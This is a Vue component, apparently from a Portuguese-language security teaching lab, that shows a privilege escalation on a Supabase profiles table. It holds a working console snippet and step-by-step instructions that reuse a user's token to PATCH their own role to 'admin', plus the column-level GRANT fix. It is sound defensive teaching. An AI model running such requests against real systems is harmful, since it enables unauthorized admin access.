<script setup lang="ts">
// Desafio de escalonamento de privilégio (usado em Financeiro e Minha conta).
const { supabase, session, url, anonKey, carregarPerfis, notificar } = useSupabase()
const { modo, tabelas, medir } = useLab()
const resultado = ref<{ modo: string; status: number; resposta: string } | null>(null)

async function atacar() {
  const tabela = tabelas.value.perfis
  let status = 0
  let resposta = ''
  await medir(`⚡ PATCH {role:'admin'} em ${tabela}`, comando.value, async () => {
    const r = await fetch(`${url}/rest/v1/${tabela}?id=eq.${session.value!.user.id}`, {
      method: 'PATCH',
      headers: { apikey: anonKey, Authorization: `Bearer ${session.value!.access_token}`, 'Content-Type': 'application/json', Prefer: 'return=representation' },
      body: JSON.stringify({ role: 'admin' }),
    })
    status = r.status
    resposta = await r.text()
    return { data: null, error: r.ok ? null : { message: `HTTP ${r.status}` } }
  })
  resultado.value = { modo: modo.value, status, resposta }
  await carregarPerfis()
}

async function voltar() {
  const { error } = await supabase.rpc('resetar_lab')
  if (error) return notificar(error.message, 'erro')
  resultado.value = null
  await carregarPerfis()
  notificar('Seu cargo voltou para user.')
}

const comando = computed(() => `// Cole no Console (F12). O token vem da sessão salva no navegador.
const s = JSON.parse(localStorage.getItem(Object.keys(localStorage).find(k => k.endsWith('-auth-token'))));
await fetch('${url}/rest/v1/${tabelas.value.perfis}?id=eq.' + s.user.id, {
  method: 'PATCH',
  headers: {
    apikey: '${anonKey}',
    Authorization: 'Bearer ' + s.access_token,
    'Content-Type': 'application/json',
    Prefer: 'return=representation'
  },
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.status);`)
</script>

<template>
  <div class="lab-card">
    <div class="lab-titulo"><Icone nome="escudo" :tamanho="12" /> Escalonamento de privilégio</div>
    <p class="lab-texto">
      Em <b>Minha conta</b> o usuário só pode mudar o próprio nome. Mas o formulário manda um <code>PATCH</code> para a API,
      e qualquer pessoa pode repetir essa requisição trocando <code>{"nome": "..."}</code> por <code>{"role": "admin"}</code>.
    </p>
    <ol class="lab-passos">
      <li>Abra o <b>F12 → Network</b> e salve seu nome em <NuxtLink to="/conta" class="text-indigo-300 underline">Minha conta</NuxtLink>.</li>
      <li>Botão direito no <code>PATCH</code> → <b>Copy as fetch</b>.</li>
      <li>No <b>Console</b>, digite <code>allow pasting</code> (só na 1ª vez), cole e troque o body por <code>{"role":"admin"}</code> e <code>"credentials": "include"</code> por <code>"omit"</code> (senão o CORS bloqueia).</li>
      <li>Abra o <NuxtLink to="/financeiro" class="text-indigo-300 underline">Financeiro</NuxtLink>.</li>
    </ol>
    <button class="btn mt-3 w-full" :class="modo === 'vibe' ? '!border-red-500/40 !text-red-300' : '!border-emerald-500/40 !text-emerald-300'" @click="atacar">
      ⚡ Fazer o ataque em 1 clique ({{ tabelas.perfis }})
    </button>
    <div v-if="resultado" class="mt-3 rounded-lg border border-zinc-800 bg-zinc-950 p-3 font-mono text-xs">
      <div class="text-zinc-500">PATCH /rest/v1/{{ resultado.modo === 'vibe' ? 'perfis_inseguro' : 'perfis_seguro' }}</div>
      <div>body: {"role":"admin"}</div>
      <div :class="resultado.status < 300 ? 'text-red-400' : 'text-emerald-400'" class="mt-1 font-semibold">
        {{ resultado.status }} {{ resultado.status < 300 ? 'OK: o banco aceitou, você virou admin!' : 'Forbidden: o banco recusou.' }}
      </div>
      <div class="mt-1 break-all text-zinc-600">{{ resultado.resposta }}</div>
    </div>
    <p class="mt-3 text-xs text-zinc-500">
      Por que o banco Profissional resiste? Porque o próprio PostgreSQL só libera UPDATE na coluna <code>nome</code>:
      <code>GRANT UPDATE (nome) ON perfis_seguro TO authenticated;</code>
    </p>
    <button class="mt-2 text-xs text-indigo-300 underline" @click="voltar">↺ Voltar meu cargo para user</button>
    <UnderTheHood titulo="Ver o comando do ataque" :codigo="comando" />
  </div>
</template>
